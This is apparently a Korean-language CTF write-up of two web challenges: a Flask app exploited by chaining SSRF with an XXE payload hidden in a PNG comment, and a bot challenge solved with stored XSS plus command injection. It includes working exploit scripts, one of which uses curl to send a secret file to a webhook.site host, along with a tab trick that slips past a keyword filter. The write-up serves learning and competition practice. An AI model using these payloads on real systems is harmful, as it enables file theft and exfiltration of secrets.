# web/DOMDOM 

### Challenge

```python
#!/usr/bin/env python

__author__ = "kiransau"
__title__ =  "DOMDOM"

import os
import json
import urllib
import random
import requests
from PIL import Image
from importlib.metadata import version
from PIL.ExifTags import TAGS
from flask import Flask, flash, request, redirect, url_for, render_template
from werkzeug.utils import secure_filename
from lxml import etree

UPLOAD_FOLDER = '/app/uploads'
ALLOWED_EXTENSIONS = {'png', 'jpg'} 

# png, jpg 확장자만 허용 

app = Flask(__name__,
            static_url_path='/static', 
            template_folder='templates')
app.config['UPLOAD_FOLDER'] = UPLOAD_FOLDER

def allowed_file(filename):
    return '.' in filename and \
           filename.rsplit('.', 1)[1].lower() in ALLOWED_EXTENSIONS
           
    # 처음 확장자만 확인하므로 이중 확장자로 우회도 가능할듯

@app.route('/', methods=['GET', 'POST'])
def upload_file():
    filename = ''
    if request.method == 'POST':
        if 'file' not in request.files:
            flash('No file part')
            return redirect(request.url)
        file = request.files['file']
        if file.filename == '':
            flash('No selected file')
            return redirect(request.url)
        if file and allowed_file(file.filename):
            filename = secure_filename(file.filename) + str(random.randrange(10000, 90000))
            file.save(os.path.join(app.config['UPLOAD_FOLDER'], filename))

    return render_template('upload.html', filename=filename)

@app.route('/check', methods=['POST', 'GET'])
def check():
    r = requests.Session()
    allow_ip = request.headers['Host']
    if request.method == 'POST':
        url = request.form['url']
        url_parsed = urllib.parse.urlparse(url).netloc 
        
        # netloc만 비교(사용자가 입력한 url 도메인 부분만 검사)
                         
        if allow_ip == url_parsed:

        # IP 주소 및 도메인만 검증하므로 서버의 내부 IP 주소에 접근 가능 
             
            get_content = r.get(url = url)
            
            # 사용자가 제공한 url을 그대로 r.get()으로 요청됨
            # SSRF 취약점
            
        else:
            return "Cannot request for that url"
        try:
            parsed_json = json.loads(get_content.content.decode())["Comment"]
            parser = etree.XMLParser(no_network=False, resolve_entities=True)
            get_doc = etree.fromstring(str(parsed_json), parser)
            
            # XML 파싱 과정에서 외부 개체(Entity) 참조 허용하는 설정 있음
            # XXE 취약점
            
            print(get_doc, "ho")
            result = etree.tostring(get_doc)
        except:
            return "Something wrong!!"
        if result: return result
        else: return "Empty head"
    else:
        return render_template('check.html') 

@app.route('/meta')
def meta():
    iname = request.args.get("image", type=str)
    try:
        name = UPLOAD_FOLDER + '/' + iname
        try:
            image = Image.open(name)
            image_dict = {
                   "Filename": image.filename,
                   "Image Size": image.size,
                   "Comment": image.info.get('Comment')
                   }
            return image_dict
        except FileNotFoundError:
            return "File not found."
    except:
        return render_template('meta.html')

if __name__ == '__main__':
    app.secret_key = "734df63066793dfe6f7e417d4d80f453"
    app.run(debug=False, host='0.0.0.0', port=9090)
```

```dockerfile
FROM python

LABEL author="kiransau"

LABEL name="DOMDOM"

RUN apt update -y \
    && pip3 install flask  \
    && pip3 install requests \
    && pip3 install pillow \
    && pip3 install lxml \ 
    && apt install supervisor cron -y

# Copy flag
COPY flag.txt /app/flag.txt

**flag 위치** 

# Setup app
RUN mkdir -p /app
RUN mkdir -p /app/uploads

# Switch working environment
WORKDIR /app

# COPY challenge
COPY challenge .

# Setup supervisor
COPY config/supervisord.conf /etc/supervisord.conf

# Changing Ownership
RUN chown -R www-data: /app \
    && chmod -R 755 /app
    
**/app 디렉터리와 내부 파일에 대해 www-data 유저에게 
소유권 부여, 읽기 및 실행 권한 설정** 

# Crontab for /uploads
COPY clear_uploads.sh /root/clear_uploads.sh
RUN chown root: /root/clear_uploads.sh
RUN chmod 700 /root/clear_uploads.sh
RUN crontab -l | { cat; echo "*/5 * * * * bash /root/clear_uploads.sh"; } | crontab -

**5분마다 clear_uploads.sh 실행, /app/uploads 폴더 주기적으로 clear함** 

# Expose port the server is reachable on
EXPOSE 9090

# Disable pycache
ENV PYTHONDONTWRITEBYTECODE=1

# Run supervisord
CMD cron && /usr/bin/supervisord -c /etc/supervisord.conf

```

### Solve

취약점을 체이닝 해야 한다.

1. Comment 필드에 XML 페이로드가 삽입된 이미지 파일 업로드하고, 
2. 파일 경로를 check 엔드포인트에 전달해 서버가 플래그값 반환하도록 유도하기 


EXIF Comment 필드에 XML 삽입)

이미지 파일의 Comment 필드에 XML을 주입하기 위해서는 이미지 파일의 EXIF(Exchangable Image File Format) 메타데이터를 수정해야 한다.

이를 위해 파이썬의 Pillow 라이브러리를 사용해 Comment 필드에 XML을 삽입한 이미지를 생성했다.

```xml
<!DOCTYPE foo [
    <!ENTITY xxe SYSTEM "file:///app/flag.txt">
]>
<foo>&xxe;</foo>
```

```python
from PIL import Image
from PIL import PngImagePlugin

# 이미지 열기
image = Image.open("./dom.png").convert('RGB')

# 메타데이터 설정
meta_data = PngImagePlugin.PngInfo()

# Comment 필드에 XXE 페이로드 삽입
payload = '<!DOCTYPE foo [ <!ENTITY xxe SYSTEM "file:///app/flag.txt"> ]><foo>&xxe;</foo>'
meta_data.add_text("Comment", payload)

# 이미지 저장 (메타데이터 포함)
image.save("payload_image.png", pnginfo=meta_data)

print("Image Created!")
```

- 위와 같이 조작한 이미지를 서버에 업로드  

```python
import requests
import re

# 파일 업로드
upload_url = "<http://chal.competitivecyber.club:9090/>"
files = {'file': open('payload_image.png', 'rb')}
response = requests.post(upload_url, files=files)

# 정규 표현식을 사용하여 "Successfully uploaded:" 다음에 오는 파일명 추출
match = re.search(r"Successfully uploaded: (.+)", response.text)

if match:
    filename = match.group(1).strip()  # 파일명 추출 및 공백 제거
    print(f"Successfully uploaded: {filename}")

    # 메타데이터 요청
    meta_url = "<http://chal.competitivecyber.club:9090/meta>"
    params = {"image": filename}  # 업로드된 파일명 사용
    meta_response = requests.get(meta_url, params=params)

    # 메타데이터 결과 출력
    print(meta_response.text)
else:
    print("Something went wrong")
```

![](images/Patroit_CTF_2024_1.png)

Comment 필드에 XML이 잘 들어간 것을 확인

![](images/Patroit_CTF_2024_2.png)

check 엔드포인트에 파일의 URL 보내기)

위처럼 JSON 형태의 파일 URL을 /check 엔드포인트에 보내면 서버가 JSON을 파싱하고, Comment 필드의 XML을 처리하면서 XXE 공격이 트리거된다.

```python
import requests

check_url = "<http://chal.competitivecyber.club:9090/check>"
send_url = "<http://chal.competitivecyber.club:9090/meta?image=payload_image.png40228>"

data = {"url": send_url}
response = requests.post(check_url, data=data)
print(response.text)
```

결과적으로 /app/flag.txt 파일의 내용이 응답으로 반환되어 플래그를 획득할 수 있었다!

![](images/Patroit_CTF_2024_3.png)

정리하자면, /check 엔드포인트에 존재하는 사용자가 제공한 URL을 그대로 HTTP 요청에 사용하는 **SSRF 취약점**을 통해 내부 파일 시스템에 접근할 수 있고, 이 과정에서 주입된 XML에서 참조하는 파일의 내용을 읽어오는 **XXE 공격**이 발생한다. 

---

# web/Open Seasame!

### Challenge

업솔빙한 챌린지

어드민 봇은 `127.0.0.1` 도메인에 `secret` 쿠키를 설정한 뒤, 사용자가 전달한 경로를 방문한다. 쿠키는 `HttpOnly`이므로 JavaScript로 직접 읽을 수 없다.

admin.js:
```js
await page.setCookie({
    name: "secret",
    value: SECRET,
    domain: "127.0.0.1",
    httpOnly: true,
});

let url = "http://127.0.0.1:1337/" + req.body.path;

if (url.includes("cal") || url.includes("%"))
    return res.send("blocked");

await page.goto(url);
```

Flask 서버의 `/api/stats`는 `username`을 그대로 저장하고, 조회할 때 HTML로 반환한다. 따라서 어드민 봇이 해당 주소를 방문하면 stored XSS가 발생한다.

server.py:
```python
@app.route('/api/stats/<string:id>')
def get_stats(id):
    for stat in stats:
        if stat['id'] == id:
            return str(stat['data'])

@app.route('/api/stats', methods=['POST'])
def add_stats():
    username = request.json['username']
    stats.append({'id': id, 'data': [username, high_score]})
```

같은 서버의 `/api/cal`에는 command injection 취약점도 있다. 

```python
modifier = request.args.get('modifier', '')
return '{"cal": "' + subprocess.getoutput("cal " + modifier) + '"}'
```

### Solve-1

Intended 방식은 필터를 통과하는 `/api/stats/<id>`에서 stored XSS를 실행한 뒤, same-origin의 `/api/cal`을 요청하는 방식이다. 이 요청에는 어드민의 `HttpOnly` 쿠키가 자동으로 포함되며, `cal`과 `%` 필터는 어드민 봇에 처음 전달한 경로에만 적용된다.

```python
# intended: stored XSS -> /api/cal command injection
import requests

CHALLENGE = "http://127.0.0.1:1337"
ADMIN = "http://127.0.0.1:1336"
WEBHOOK = "https://webhook.site/~~~"

xss = f"""<script>
fetch("/api/cal?modifier=;cat%20secret.txt")
  .then(response => response.text())
  .then(data => location =
    "{WEBHOOK}?data=" + encodeURIComponent(btoa(data)))
</script>"""

stat_id = requests.post(
    f"{CHALLENGE}/api/stats",
    json={"username": xss, "high_score": 0},
).json()["id"]

requests.post(
    f"{ADMIN}/visit",
    data={"path": f"api/stats/{stat_id}"},
)
```

### Solve-2

Unintended 방식은 Node와 Chromium의 URL 정규화 차이를 활용한다. Node의 `includes("cal")`는 탭이 포함된 `ca\tl`을 허용하지만, `page.goto()`를 처리하는 Chromium은 탭을 제거해 실제로는 `/api/cal`에 접근한다.

```python
# unintended: "ca\\tl" -> Chromium normalizes it to "cal"
import requests

ADMIN = "http://127.0.0.1:1336"
WEBHOOK = "https://webhook.site/~~~"

requests.post(
    f"{ADMIN}/visit",
    data={
        "path": (
            "api/ca\tl?"
            f"modifier=;curl -X POST --data-binary @secret.txt {WEBHOOK}"
        )
    },
)
```
